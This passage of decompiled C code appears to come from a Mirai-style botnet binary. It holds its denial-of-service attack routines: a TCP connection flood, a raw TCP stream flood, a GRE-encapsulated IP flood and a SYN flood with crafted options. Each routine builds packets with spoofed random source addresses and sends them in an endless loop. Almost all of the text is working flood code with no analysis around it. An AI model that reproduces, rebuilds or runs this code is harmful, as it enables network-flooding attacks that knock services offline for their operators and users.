  socklen_t local_30;
  int local_2c [2];
  
  if (param_1 != 0) {
    local_cc = attack_get_opt_int(param_3,param_4,0,0x200);
    if (local_cc == 1) {
      local_cc = 900;
      bVar1 = true;
    }
    else if ((int)local_cc < 1) {
      local_cc = 1;
      bVar1 = false;
    }
    else if ((int)local_cc < 0xffd8) {
      bVar1 = false;
    }
    else {
      local_cc = 0xffd7;
      bVar1 = false;
    }
    uVar2 = attack_get_opt_int(param_3,param_4,7,0x50);
    __s = malloc(local_cc);
    __ptr = (uint *)calloc(1000,0xc);
    if (__ptr == (uint *)0x0 || __s == (void *)0x0) {
      free(__s);
      free(__ptr);
    }
    else {
      uVar8 = uVar2 & 0xffff;
      bVar10 = uVar8 != 0;
      if (bVar10) {
        uVar8 = uVar2 & 0xff;
      }
      local_48.sa_data[10] = '\0';
      local_48.sa_data[0xb] = '\0';
      local_48.sa_data[0xc] = '\0';
      local_48.sa_data[0xd] = '\0';
      local_48.sa_data[6] = '\0';
      local_48.sa_data[7] = '\0';
      local_48.sa_data[8] = '\0';
      local_48.sa_data[9] = '\0';
      local_48.sa_data._0_2_ = extraout_r12;
      if (bVar10) {
        local_48.sa_data._0_2_ = (ushort)(uVar8 << 8) | (ushort)(byte)(uVar2 >> 8);
      }
      local_48.sa_data._2_4_ = *(undefined4 *)(param_2 + 0x10);
      if (!bVar10) {
        local_48.sa_data._0_2_ = 0x5000;
      }
      local_48.sa_family = 2;
      memset(__s,0,local_cc);
      puVar7 = __ptr;
      do {
        *puVar7 = 0xffffffff;
        puVar7[2] = 0;
        puVar7[1] = 0;
        puVar7 = puVar7 + 3;
      } while (puVar7 != __ptr + 3000);
      while( true ) {
        local_30 = 4;
        local_2c[0] = 0;
        puVar7 = __ptr;
        __n = local_cc;
        if (*DAT_0000a284 != 0) break;
        do {
          uVar2 = puVar7[1];
          if (uVar2 == 1) {
            local_c8.fds_bits[0] = 0;
            iVar3 = 4;
            do {
              iVar9 = iVar3;
              *(undefined4 *)((int)local_c8.fds_bits + iVar9) = 0;
              iVar3 = iVar9 + 4;
            } while (iVar9 + 4 != 0x80);
            uVar2 = *puVar7;
            local_c8.fds_bits[uVar2 >> 5] =
                 local_c8.fds_bits[uVar2 >> 5] | iVar9 + -0x7b << (uVar2 & 0x1f);
            local_38.tv_usec = 10;
            local_38.tv_sec = 0;
            iVar3 = select(uVar2 + iVar9 + -0x7b,(fd_set *)0x0,&local_c8,(fd_set *)0x0,&local_38);
            if (iVar3 == -1) {
              piVar6 = __errno_location();
              if (*piVar6 == 4) goto LAB_0000a0e0;
              close(*puVar7);
              *puVar7 = 0xffffffff;
              puVar7[2] = 0;
              puVar7[1] = 0;
            }
            else if (iVar3 == 1) {
              local_2c[0] = 0;
              local_30 = 4;
              getsockopt(*puVar7,1,4,local_2c,&local_30);
              if (local_2c[0] == 0) {
                puVar7[1] = 2;
              }
              else {
                close(*puVar7);
                *puVar7 = 0xffffffff;
                puVar7[2] = 0;
                puVar7[1] = 0;
              }
            }
            else {
LAB_0000a0e0:
              uVar2 = puVar7[2];
              tVar4 = time((time_t *)0x0);
              if ((int)(uVar2 + 5) < tVar4) {
                close(*puVar7);
                *puVar7 = 0xffffffff;
                puVar7[2] = 0;
                puVar7[1] = 0;
              }
            }
          }
          else if (uVar2 == 2) {
            if (bVar1) {
              uVar2 = rand_next();
              __n = uVar2 + (uint)((ulonglong)uVar2 * (ulonglong)DAT_0000a288 >> 0x27) * -400 + 500;
            }
            rand_str(__s,__n);
            sVar5 = send(*puVar7,__s,__n,0x4000);
            if (sVar5 == -1) {
              piVar6 = __errno_location();
              if ((*piVar6 != 0xb) && (*piVar6 != 4)) {
                close(*puVar7);
                *puVar7 = 0xffffffff;
                puVar7[2] = 0;
                puVar7[1] = 0;
              }
            }
          }
          else if (uVar2 == 0) {
            uVar2 = socket(2,1,0);
            *puVar7 = uVar2;
            if (uVar2 != 0xffffffff) {
              uVar8 = fcntl(uVar2,3,0);
              fcntl(uVar2,4,uVar8 | 0x800);
              piVar6 = __errno_location();
              *piVar6 = 0;
              iVar3 = connect(*puVar7,&local_48,0x10);
              if ((iVar3 == -1) && (*piVar6 == 0x73)) {
                puVar7[1] = 1;
                uVar2 = time((time_t *)0x0);
                puVar7[2] = uVar2;
              }
              else {
                close(*puVar7);
                *puVar7 = 0xffffffff;
                puVar7[2] = 0;
              }
            }
          }
          puVar7 = puVar7 + 3;
        } while (puVar7 != __ptr + 3000);
      }
      iVar3 = 0;
      do {
        piVar6 = (int *)(iVar3 + (int)__ptr);
        iVar3 = iVar3 + 0xc;
        if (*piVar6 != -1) {
          close(*piVar6);
        }
      } while (iVar3 != 12000);
      free(__ptr);
      free(__s);
    }
  }
  return;
}

// ---- attack_tcp_syn @ 0000a9ec ----

void attack_tcp_syn(void)

{
  tcp_no_options();
  return;
}

// ---- attack_tcp_ack @ 0000aa14 ----

void attack_tcp_ack(void)

{
  tcp_no_options();
  return;
}

// ---- attack_tcpstream @ 0000aa3c ----

void attack_tcpstream(size_t param_1,sockaddr *param_2,undefined4 param_3,undefined4 param_4)

{
  int *piVar1;
  byte bVar2;
  byte bVar3;
  char cVar4;
  byte bVar5;
  byte bVar6;
  byte bVar7;
  byte bVar8;
  byte bVar9;
  byte bVar10;
  char cVar11;
  ushort uVar12;
  ushort uVar13;
  ushort uVar14;
  undefined2 uVar15;
  uint uVar16;
  uint uVar17;
  int iVar18;
  int iVar19;
  void *__ptr;
  int __fd;
  int iVar20;
  byte *pbVar21;
  uint uVar22;
  undefined4 uVar23;
  uint uVar24;
  void *__buf;
  sockaddr *psVar25;
  size_t sVar26;
  undefined4 local_34;
  undefined4 local_30;
  undefined4 local_2c [2];
  
  bVar2 = attack_get_opt_int(param_3,param_4,2,0);
  uVar12 = attack_get_opt_int(param_3,param_4,3,0xffff);
  bVar3 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar4 = attack_get_opt_int(param_3,param_4,5,0);
  uVar13 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar14 = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar16 = attack_get_opt_int(param_3,param_4,0x11,0xffff);
  uVar17 = attack_get_opt_int(param_3,param_4,0x12,0xffff);
  bVar5 = attack_get_opt_int(param_3,param_4,0xb,0);
  bVar6 = attack_get_opt_int(param_3,param_4,0xc,1);
  bVar7 = attack_get_opt_int(param_3,param_4,0xd,0);
  bVar8 = attack_get_opt_int(param_3,param_4,0xe,0);
  bVar9 = attack_get_opt_int(param_3,param_4,0xf,0);
  bVar10 = attack_get_opt_int(param_3,param_4,0x10,0);
  iVar18 = attack_get_opt_int(param_3,param_4,0,0x200);
  cVar11 = attack_get_opt_int(param_3,param_4,1,1);
  iVar19 = attack_get_source(param_3,param_4);
  if ((param_1 != 0) && (__ptr = calloc(param_1,4), __ptr != (void *)0x0)) {
    local_2c[0] = 1;
    __fd = socket(2,3,6);
    if (__fd != -1) {
      iVar20 = setsockopt(__fd,0,3,local_2c,4);
      if (iVar20 == -1) {
        close(__fd);
      }
      else {
        if (0x5bd < iVar18) {
          iVar18 = 0x5be;
        }
        local_34 = 1;
        local_30 = 0;
        setsockopt(__fd,1,0x15,&local_34,8);
        sVar26 = 0;
        psVar25 = param_2;
        do {
          pbVar21 = (byte *)calloc(0x5e6,1);
          iVar20 = (iVar18 + 0x28) * 0x10000;
          *(byte **)((int)__ptr + sVar26 * 4) = pbVar21;
          sVar26 = sVar26 + 1;
          if (pbVar21 != (byte *)0x0) {
            *pbVar21 = *pbVar21 & 0x4f | 0x40;
            *pbVar21 = *pbVar21 & 0xf5 | 5;
            *(ushort *)(pbVar21 + 2) =
                 (ushort)((uint)iVar20 >> 8) | (ushort)(byte)((uint)iVar20 >> 0x18);
            pbVar21[1] = bVar2;
            *(ushort *)(pbVar21 + 4) = uVar12 >> 8 | uVar12 << 8;
            pbVar21[8] = bVar3;
            if (cVar4 != '\0') {
              pbVar21[6] = 0x40;
              pbVar21[7] = 0;
            }
            uVar23 = *(undefined4 *)(psVar25 + 1);
            pbVar21[9] = 6;
            *(undefined4 *)(pbVar21 + 0x10) = uVar23;
            *(int *)(pbVar21 + 0xc) = iVar19;
            *(ushort *)(pbVar21 + 0x14) = uVar13 >> 8 | uVar13 << 8;
            pbVar21[0x21] = pbVar21[0x21] & 0xdf | (bVar5 & 1) << 5;
            pbVar21[0x21] = pbVar21[0x21] & 0xef | (bVar6 & 1) << 4;
            pbVar21[0x21] = pbVar21[0x21] & 0xf7 | (bVar7 & 1) << 3;
            pbVar21[0x20] = pbVar21[0x20] & 0x5f | 0x50;
            *(ushort *)(pbVar21 + 0x16) = uVar14 >> 8 | uVar14 << 8;
            *(uint *)(pbVar21 + 0x18) =
                 uVar16 >> 0x18 | (uVar16 & 0xff0000) >> 8 | (uVar16 & 0xff00) << 8 | uVar16 << 0x18
            ;
            *(uint *)(pbVar21 + 0x1c) =
                 uVar17 >> 0x18 | (uVar17 & 0xff0000) >> 8 | (uVar17 & 0xff00) << 8 | uVar17 << 0x18
            ;
            pbVar21[0x21] = pbVar21[0x21] & 0xfb | (bVar8 & 1) << 2;
            pbVar21[0x21] = pbVar21[0x21] & 0xfd | (bVar9 & 1) << 1;
            pbVar21[0x21] = bVar10 & 1 | pbVar21[0x21] & 0xfe;
            uVar15 = rand_next();
            *(undefined2 *)(pbVar21 + 0x22) = uVar15;
            rand_str(pbVar21 + 0x28,iVar18);
          }
          piVar1 = DAT_0000b158;
          psVar25 = (sockaddr *)(psVar25[1].sa_data + 6);
        } while (sVar26 != param_1);
        while (*piVar1 == 0) {
          if (param_1 != 0) {
            sVar26 = 0;
            psVar25 = param_2;
            do {
              __buf = *(void **)((int)__ptr + sVar26 * 4);
              if (__buf != (void *)0x0) {
                if ((byte)psVar25[1].sa_data[2] < 0x20) {
                  uVar24._0_2_ = psVar25[1].sa_family;
                  uVar24._2_1_ = psVar25[1].sa_data[0];
                  uVar24._3_1_ = psVar25[1].sa_data[1];
                  uVar22 = rand_next();
                  uVar22 = (uVar24 >> 0x18 | (uVar24 & 0xff0000) >> 8 | (uVar24 & 0xff00) << 8 |
                           uVar24 << 0x18) + (uVar22 >> psVar25[1].sa_data[2]);
                  *(uint *)((int)__buf + 0x10) =
                       uVar22 >> 0x18 | (uVar22 & 0xff0000) >> 8 | (uVar22 & 0xff00) << 8 |
                       uVar22 * 0x1000000;
                }
                if (iVar19 == -1) {
                  do {
                    do {
                      uVar22 = rand_next();
                    } while (0xfffffffd < uVar22 - 1);
                  } while ((uVar22 >> 0x18 == 0) || (uVar22 >> 0x18 == 0xff));
                  *(uint *)((int)__buf + 0xc) = uVar22;
                }
                if (uVar12 == 0xffff) {
                  uVar15 = rand_next();
                  *(undefined2 *)((int)__buf + 4) = uVar15;
                }
                if (uVar13 == 0xffff) {
                  uVar15 = rand_next();
                  *(undefined2 *)((int)__buf + 0x14) = uVar15;
                }
                if (uVar14 == 0xffff) {
                  uVar15 = rand_next();
                  *(undefined2 *)((int)__buf + 0x16) = uVar15;
                }
                if (uVar16 == 0xffff) {
                  uVar23 = rand_next();
                  *(undefined4 *)((int)__buf + 0x18) = uVar23;
                }
                if (uVar17 == 0xffff) {
                  uVar23 = rand_next();
                  *(undefined4 *)((int)__buf + 0x1c) = uVar23;
                }
                if (cVar11 != '\0') {
                  rand_str((int)__buf + 0x28,iVar18);
                }
                *(undefined2 *)((int)__buf + 10) = 0;
                uVar15 = checksum_generic(__buf,0x14);
                uVar22 = (iVar18 + 0x14) * 0x10000;
                *(undefined2 *)((int)__buf + 10) = uVar15;
                *(undefined2 *)((int)__buf + 0x24) = 0;
                uVar15 = checksum_tcpudp(__buf,(undefined2 *)((int)__buf + 0x14),
                                         uVar22 >> 8 & 0xff00 | uVar22 >> 0x18);
                *(undefined2 *)((int)__buf + 0x24) = uVar15;
                *(undefined2 *)psVar25->sa_data = *(undefined2 *)((int)__buf + 0x16);
                sendto(__fd,__buf,iVar18 + 0x28,0x4000,psVar25,0x10);
              }
              sVar26 = sVar26 + 1;
              psVar25 = (sockaddr *)(psVar25[1].sa_data + 6);
            } while (sVar26 != param_1);
          }
        }
        close(__fd);
        if (param_1 != 0) {
          sVar26 = 0;
          do {
            iVar18 = sVar26 * 4;
            sVar26 = sVar26 + 1;
            free(*(void **)((int)__ptr + iVar18));
          } while (sVar26 != param_1);
        }
      }
    }
    free(__ptr);
  }
  return;
}

// ---- attack_gre_ip @ 0000b15c ----

void attack_gre_ip(size_t param_1,sockaddr *param_2,undefined4 param_3,undefined4 param_4)

{
  byte bVar1;
  byte bVar2;
  char cVar3;
  char cVar4;
  char cVar5;
  ushort uVar6;
  ushort uVar7;
  ushort uVar8;
  ushort uVar9;
  undefined2 uVar10;
  short sVar11;
  uint uVar12;
  int iVar13;
  void *__ptr;
  int __fd;
  int iVar14;
  byte *pbVar15;
  uint uVar16;
  sockaddr *psVar17;
  size_t sVar18;
  void *__buf;
  uint uVar19;
  undefined4 uVar20;
  bool bVar21;
  undefined4 local_34;
  undefined4 local_30;
  undefined4 local_2c [2];
  
  bVar1 = attack_get_opt_int(param_3,param_4,2,0);
  uVar6 = attack_get_opt_int(param_3,param_4,3,0xffff);
  bVar2 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar3 = attack_get_opt_int(param_3,param_4,5,1);
  uVar7 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar8 = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar12 = attack_get_opt_int(param_3,param_4,0,0x200);
  cVar4 = attack_get_opt_int(param_3,param_4,1,1);
  cVar5 = attack_get_opt_int(param_3,param_4,0x13,0);
  iVar13 = attack_get_source(param_3,param_4);
  if ((param_1 != 0) && (__ptr = calloc(param_1,4), __ptr != (void *)0x0)) {
    local_2c[0] = 1;
    __fd = socket(2,3,0xff);
    if (__fd != -1) {
      iVar14 = setsockopt(__fd,0,3,local_2c,4);
      if (iVar14 == -1) {
        close(__fd);
      }
      else {
        if (0x5bd < (int)uVar12) {
          uVar12 = 0x5be;
        }
        local_34 = 1;
        local_30 = 0;
        setsockopt(__fd,1,0x15,&local_34,8);
        sVar18 = 0;
        psVar17 = param_2;
        do {
          pbVar15 = (byte *)calloc(0x5e6,1);
          *(byte **)((int)__ptr + sVar18 * 4) = pbVar15;
          if (pbVar15 != (byte *)0x0) {
            *pbVar15 = *pbVar15 & 0x4f | 0x40;
            *pbVar15 = *pbVar15 & 0xf5 | 5;
            iVar14 = uVar12 * 0x10000 + 0x340000;
            pbVar15[1] = bVar1;
            uVar9 = uVar6 & 0xff;
            bVar21 = cVar3 != '\0';
            *(ushort *)(pbVar15 + 2) =
                 (ushort)((uint)iVar14 >> 8) | (ushort)(byte)((uint)iVar14 >> 0x18);
            *(ushort *)(pbVar15 + 4) = uVar6 >> 8 | uVar9 << 8;
            if (bVar21) {
              uVar9 = 0x40;
            }
            pbVar15[8] = bVar2;
            pbVar15[9] = 0x2f;
            if (bVar21) {
              *(ushort *)(pbVar15 + 6) = uVar9;
            }
            pbVar15[0x16] = 8;
            pbVar15[0x17] = 0;
            pbVar15[0x18] = pbVar15[0x18] & 0x4f | 0x40;
            uVar19 = ~(uint)uVar6;
            uVar20 = *(undefined4 *)(psVar17 + 1);
            pbVar15[0x18] = pbVar15[0x18] & 0xf5 | 5;
            uVar9 = (ushort)((uVar19 << 0x10) >> 8) | (ushort)(byte)(uVar19 >> 8);
            iVar14 = ((uVar12 & 0xffff) + 0x1c) * 0x10000;
            pbVar15[0x19] = bVar1;
            *(ushort *)(pbVar15 + 0x1c) = uVar9;
            *(int *)(pbVar15 + 0xc) = iVar13;
            if (bVar21) {
              uVar9 = 0x40;
            }
            *(undefined4 *)(pbVar15 + 0x10) = uVar20;
            *(ushort *)(pbVar15 + 0x1a) =
                 (ushort)((uint)iVar14 >> 8) | (ushort)(byte)((uint)iVar14 >> 0x18);
            pbVar15[0x20] = bVar2;
            if (bVar21) {
              *(ushort *)(pbVar15 + 0x1e) = uVar9;
            }
            pbVar15[0x21] = 0x11;
            do {
              do {
                uVar19 = rand_next();
              } while (0xfffffffd < uVar19 - 1);
            } while ((uVar19 >> 0x18 == 0) || (uVar19 >> 0x18 == 0xff));
            *(uint *)(pbVar15 + 0x24) = uVar19;
            if (cVar5 == '\0') {
              do {
                do {
                  uVar19 = rand_next();
                } while (0xfffffffd < uVar19 - 1);
              } while ((uVar19 >> 0x18 == 0) || (uVar19 >> 0x18 == 0xff));
            }
            else {
              uVar19 = *(uint *)(pbVar15 + 0x10);
            }
            iVar14 = ((uVar12 & 0xffff) + 8) * 0x10000;
            *(uint *)(pbVar15 + 0x28) = uVar19;
            *(ushort *)(pbVar15 + 0x30) =
                 (ushort)((uint)iVar14 >> 8) | (ushort)(byte)((uint)iVar14 >> 0x18);
            *(ushort *)(pbVar15 + 0x2c) = uVar7 >> 8 | uVar7 << 8;
            *(ushort *)(pbVar15 + 0x2e) = uVar8 >> 8 | uVar8 << 8;
          }
          sVar18 = sVar18 + 1;
          psVar17 = (sockaddr *)(psVar17[1].sa_data + 6);
        } while (sVar18 != param_1);
        while (*DAT_0000b7b0 == 0) {
          while (param_1 != 0) {
            sVar18 = 0;
            psVar17 = param_2;
            do {
              __buf = *(void **)((int)__ptr + sVar18 * 4);
              if (__buf != (void *)0x0) {
                if ((byte)psVar17[1].sa_data[2] < 0x20) {
                  uVar16._0_2_ = psVar17[1].sa_family;
                  uVar16._2_1_ = psVar17[1].sa_data[0];
                  uVar16._3_1_ = psVar17[1].sa_data[1];
                  uVar19 = rand_next();
                  uVar19 = (uVar16 >> 0x18 | (uVar16 & 0xff0000) >> 8 | (uVar16 & 0xff00) << 8 |
                           uVar16 << 0x18) + (uVar19 >> psVar17[1].sa_data[2]);
                  *(uint *)((int)__buf + 0x10) =
                       uVar19 >> 0x18 | (uVar19 & 0xff0000) >> 8 | (uVar19 & 0xff00) << 8 |
                       uVar19 * 0x1000000;
                }
                if (iVar13 == -1) {
                  do {
                    do {
                      uVar19 = rand_next();
                    } while (0xfffffffd < uVar19 - 1);
                  } while ((uVar19 >> 0x18 == 0) || (uVar19 >> 0x18 == 0xff));
                  *(uint *)((int)__buf + 0xc) = uVar19;
                }
                if (uVar6 == 0xffff) {
                  sVar11 = rand_next();
                  *(short *)((int)__buf + 4) = sVar11;
                  *(ushort *)((int)__buf + 0x1c) = ~(sVar11 - 1000U);
                }
                if (uVar7 == 0xffff) {
                  uVar10 = rand_next();
                  *(undefined2 *)((int)__buf + 0x2c) = uVar10;
                }
                if (uVar8 == 0xffff) {
                  uVar10 = rand_next();
                  *(undefined2 *)((int)__buf + 0x2e) = uVar10;
                }
                if (cVar5 == '\0') {
                  do {
                    do {
                      uVar19 = rand_next();
                    } while (0xfffffffd < uVar19 - 1);
                  } while ((uVar19 >> 0x18 == 0) || (uVar19 >> 0x18 == 0xff));
                }
                else {
                  uVar19 = *(uint *)((int)__buf + 0x10);
                }
                *(uint *)((int)__buf + 0x28) = uVar19;
                if (cVar4 != '\0') {
                  rand_str((int)__buf + 0x34,uVar12);
                }
                *(undefined2 *)((int)__buf + 10) = 0;
                uVar10 = checksum_generic(__buf,0x14);
                *(undefined2 *)((int)__buf + 10) = uVar10;
                *(undefined2 *)((int)__buf + 0x22) = 0;
                uVar10 = checksum_generic((int)__buf + 0x18,0x14);
                *(undefined2 *)((int)__buf + 0x22) = uVar10;
                *(undefined2 *)((int)__buf + 0x32) = 0;
                uVar10 = checksum_tcpudp((int)__buf + 0x18,(undefined2 *)((int)__buf + 0x2c),
                                         *(undefined2 *)((int)__buf + 0x30),uVar12 + 8);
                *(undefined4 *)(psVar17->sa_data + 2) = *(undefined4 *)((int)__buf + 0x10);
                *(undefined2 *)((int)__buf + 0x32) = uVar10;
                psVar17->sa_family = 2;
                psVar17->sa_data[0] = '\0';
                psVar17->sa_data[1] = '\0';
                sendto(__fd,__buf,uVar12 + 0x34,0x4000,psVar17,0x10);
              }
              sVar18 = sVar18 + 1;
              psVar17 = (sockaddr *)(psVar17[1].sa_data + 6);
            } while (sVar18 != param_1);
            if (*DAT_0000b7b0 != 0) goto LAB_0000b66c;
          }
        }
LAB_0000b66c:
        close(__fd);
        if (param_1 != 0) {
          sVar18 = 0;
          do {
            iVar13 = sVar18 * 4;
            sVar18 = sVar18 + 1;
            free(*(void **)((int)__ptr + iVar13));
          } while (sVar18 != param_1);
        }
      }
    }
    free(__ptr);
  }
  return;
}

// ---- attack_wraflood @ 0000b7b4 ----

void attack_wraflood(size_t param_1,sockaddr *param_2,undefined4 param_3,undefined4 param_4)

{
  int *piVar1;
  byte bVar2;
  byte bVar3;
  byte bVar4;
  byte bVar5;
  byte bVar6;
  byte bVar7;
  byte bVar8;
  byte bVar9;
  ushort uVar10;
  ushort uVar11;
  ushort uVar12;
  undefined2 uVar13;
  uint uVar14;
  uint uVar15;
  int iVar16;
  void *__ptr;
  int __fd;
  int iVar17;
  byte *pbVar18;
  uint uVar19;
  uint uVar20;
  byte bVar21;
  void *__buf;
  sockaddr *psVar22;
  size_t sVar23;
  undefined4 uVar24;
  int aiStack_a0 [4];
  int iStack_90;
  int iStack_8c;
  int iStack_88;
  int iStack_84;
  int local_80;
  int iStack_7c;
  int iStack_78;
  undefined4 local_74 [4];
  undefined4 local_64;
  undefined4 uStack_60;
  undefined4 uStack_5c;
  undefined4 uStack_58;
  undefined4 local_54;
  undefined1 auStack_4d [3];
  undefined1 local_4a;
  char local_46;
  char local_41;
  undefined1 local_40;
  char local_3f;
  char local_3e;
  undefined4 local_34;
  undefined4 local_30;
  undefined4 local_2c [2];
  
  bVar2 = attack_get_opt_int(param_3,param_4,2,0);
  uVar10 = attack_get_opt_int(param_3,param_4,3,0xffff);
  bVar3 = attack_get_opt_int(param_3,param_4,4,0x40);
  attack_get_opt_int(param_3,param_4,5,0);
  uVar11 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar12 = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar14 = attack_get_opt_int(param_3,param_4,0x11,0xffff);
  uVar15 = attack_get_opt_int(param_3,param_4,0x12,0);
  bVar4 = attack_get_opt_int(param_3,param_4,0xb,0);
  bVar5 = attack_get_opt_int(param_3,param_4,0xc,0);
  bVar6 = attack_get_opt_int(param_3,param_4,0xd,0);
  bVar7 = attack_get_opt_int(param_3,param_4,0xe,0);
  bVar8 = attack_get_opt_int(param_3,param_4,0xf,1);
  bVar9 = attack_get_opt_int(param_3,param_4,0x10,0);
  iVar16 = attack_get_source(param_3,param_4);
  if ((param_1 != 0) && (__ptr = calloc(param_1,4), __ptr != (void *)0x0)) {
    local_2c[0] = 1;
    __fd = socket(2,3,6);
    if (__fd != -1) {
      iVar17 = setsockopt(__fd,0,3,local_2c,4);
      if (iVar17 == -1) {
        close(__fd);
      }
      else {
        local_34 = 1;
        local_30 = 0;
        setsockopt(__fd,1,0x15,&local_34,8);
        sVar23 = 0;
        psVar22 = param_2;
        do {
          aiStack_a0[0] = *DAT_0000bf88;
          aiStack_a0[1] = DAT_0000bf88[1];
          aiStack_a0[2] = DAT_0000bf88[2];
          aiStack_a0[3] = DAT_0000bf88[3];
          iStack_90 = DAT_0000bf88[4];
          iStack_8c = DAT_0000bf88[5];
          iStack_88 = DAT_0000bf88[6];
          iStack_84 = DAT_0000bf88[7];
          local_80 = DAT_0000bf88[8];
          iStack_7c = DAT_0000bf88[9];
          iStack_78 = DAT_0000bf88[10];
          memcpy(auStack_4d,DAT_0000bf8c,0x19);
          local_74[0] = *DAT_0000bf90;
          local_74[1] = DAT_0000bf90[1];
          local_74[2] = DAT_0000bf90[2];
          local_74[3] = DAT_0000bf90[3];
          local_64 = DAT_0000bf90[4];
          uStack_60 = DAT_0000bf90[5];
          uStack_5c = DAT_0000bf90[6];
          uStack_58 = DAT_0000bf90[7];
          local_54 = DAT_0000bf90[8];
          pbVar18 = (byte *)calloc(0x5e6,1);
          *(byte **)((int)__ptr + sVar23 * 4) = pbVar18;
          if (pbVar18 != (byte *)0x0) {
            *pbVar18 = *pbVar18 & 0x4f | 0x40;
            bVar21 = bVar3;
            if (bVar3 == 0) {
              bVar21 = 0x40;
            }
            uVar24 = *(undefined4 *)(psVar22 + 1);
            *pbVar18 = *pbVar18 & 0xf5 | 5;
            pbVar18[8] = bVar21;
            pbVar18[9] = 6;
            *(ushort *)(pbVar18 + 4) = uVar10 >> 8 | uVar10 << 8;
            pbVar18[1] = bVar2;
            *(ushort *)(pbVar18 + 0x14) = uVar11 >> 8 | uVar11 << 8;
            *(undefined4 *)(pbVar18 + 0x10) = uVar24;
            *(int *)(pbVar18 + 0xc) = iVar16;
            pbVar18[2] = 0;
            pbVar18[3] = 0x40;
            pbVar18[6] = 0x40;
            pbVar18[7] = 0;
            pbVar18[0x21] = pbVar18[0x21] & 0xdf | (bVar4 & 1) << 5;
            pbVar18[0x21] = pbVar18[0x21] & 0xef | (bVar5 & 1) << 4;
            pbVar18[0x21] = pbVar18[0x21] & 0xf7 | (bVar6 & 1) << 3;
            pbVar18[0x21] = pbVar18[0x21] & 0xfb | (bVar7 & 1) << 2;
            pbVar18[0x21] = pbVar18[0x21] & 0xfd | (bVar8 & 1) << 1;
            *(ushort *)(pbVar18 + 0x16) = uVar12 >> 8 | uVar12 << 8;
            *(uint *)(pbVar18 + 0x18) =
                 uVar14 >> 0x18 | (uVar14 & 0xff0000) >> 8 | (uVar14 & 0xff00) << 8 | uVar14 << 0x18
            ;
            *(uint *)(pbVar18 + 0x1c) =
                 uVar15 >> 0x18 | (uVar15 & 0xff0000) >> 8 | (uVar15 & 0xff00) << 8 | uVar15 << 0x18
            ;
            pbVar18[0x21] = bVar9 & 1 | pbVar18[0x21] & 0xfe;
            uVar19 = rand_next();
            local_4a = (undefined1)
                       local_74[(uint)((ulonglong)uVar19 * (ulonglong)DAT_0000bf94 >> 0x21) * -9 +
                                uVar19];
            uVar19 = rand_next();
            local_46 = (char)uVar19 +
                       (char)(uint)((ulonglong)uVar19 * (ulonglong)DAT_0000bf98 >> 0x22) * -6 +
                       '\x06';
            uVar20 = rand_next();
            uVar19 = DAT_0000bf9c;
            local_41 = (char)uVar20 +
                       (char)(uint)((ulonglong)uVar20 * (ulonglong)DAT_0000bf9c >> 0x24) * '\x06' +
                       '\x01';
            uVar20 = rand_next();
            iVar17 = uVar20 + (uint)((ulonglong)uVar20 * (ulonglong)uVar19 >> 0x24) * -0xfa + 1;
            local_40 = (undefined1)iVar17;
            uVar20 = rand_next(iVar17,(int)((ulonglong)uVar20 * (ulonglong)uVar19));
            local_3f = (char)uVar20 +
                       (char)(uint)((ulonglong)uVar20 * (ulonglong)uVar19 >> 0x24) * '\x06' + '\x01'
            ;
            uVar20 = rand_next();
            local_3e = (char)uVar20 +
                       (char)(uint)((ulonglong)uVar20 * (ulonglong)uVar19 >> 0x24) * '\x06' + '\x01'
            ;
            uVar19 = rand_next();
            *(ushort *)(pbVar18 + 0x22) =
                 (ushort)((uint)(aiStack_a0
                                 [(uint)((ulonglong)uVar19 * (ulonglong)DAT_0000bfa0 >> 0x23) * -0xb
                                  + uVar19] << 0x10) >> 8) |
                 (ushort)(byte)((uint)aiStack_a0
                                      [(uint)((ulonglong)uVar19 * (ulonglong)DAT_0000bfa0 >> 0x23) *
                                       -0xb + uVar19] >> 8);
            memcpy(pbVar18 + 0x28,auStack_4d,0x18);
            pbVar18[0x20] = pbVar18[0x20] & 0xbf | 0xb0;
          }
          piVar1 = DAT_0000bfa4;
          sVar23 = sVar23 + 1;
          psVar22 = (sockaddr *)(psVar22[1].sa_data + 6);
        } while (sVar23 != param_1);
        while (*piVar1 == 0) {
          if (param_1 != 0) {
            sVar23 = 0;
            psVar22 = param_2;
            do {
              __buf = *(void **)((int)__ptr + sVar23 * 4);
              if (__buf != (void *)0x0) {
                if ((byte)psVar22[1].sa_data[2] < 0x20) {
                  uVar20._0_2_ = psVar22[1].sa_family;
                  uVar20._2_1_ = psVar22[1].sa_data[0];
                  uVar20._3_1_ = psVar22[1].sa_data[1];
                  uVar19 = rand_next();
                  uVar19 = (uVar20 >> 0x18 | (uVar20 & 0xff0000) >> 8 | (uVar20 & 0xff00) << 8 |
                           uVar20 << 0x18) + (uVar19 >> psVar22[1].sa_data[2]);
                  *(uint *)((int)__buf + 0x10) =
                       uVar19 >> 0x18 | (uVar19 & 0xff0000) >> 8 | (uVar19 & 0xff00) << 8 |
                       uVar19 * 0x1000000;
                }
                if (iVar16 == -1) {
                  do {
                    do {
                      uVar19 = rand_next();
                    } while (0xfffffffd < uVar19 - 1);
                  } while ((uVar19 >> 0x18 == 0) || (uVar19 >> 0x18 == 0xff));
                  *(uint *)((int)__buf + 0xc) = uVar19;
                }
                if (uVar10 == 0xffff) {
                  uVar13 = rand_next();
                  *(undefined2 *)((int)__buf + 4) = uVar13;
                }
                if (uVar11 == 0xffff) {
                  uVar13 = rand_next();
                  *(undefined2 *)((int)__buf + 0x14) = uVar13;
                }
                if (uVar12 == 0xffff) {
                  uVar13 = rand_next();
                  *(undefined2 *)((int)__buf + 0x16) = uVar13;
                }
                if (uVar14 == 0xffff) {
                  uVar24 = rand_next();
                  *(undefined4 *)((int)__buf + 0x18) = uVar24;
                }
                if (uVar15 == 0xffff) {
                  uVar24 = rand_next();
                  *(undefined4 *)((int)__buf + 0x1c) = uVar24;
                }
                *(undefined2 *)((int)__buf + 10) = 0;
                uVar13 = checksum_generic(__buf,0x14);
                *(undefined2 *)((int)__buf + 10) = uVar13;
                *(undefined2 *)((int)__buf + 0x24) = 0;
                uVar13 = checksum_tcpudp(__buf,(undefined2 *)((int)__buf + 0x14),0x2c00,0x2c);
                *(undefined2 *)((int)__buf + 0x24) = uVar13;
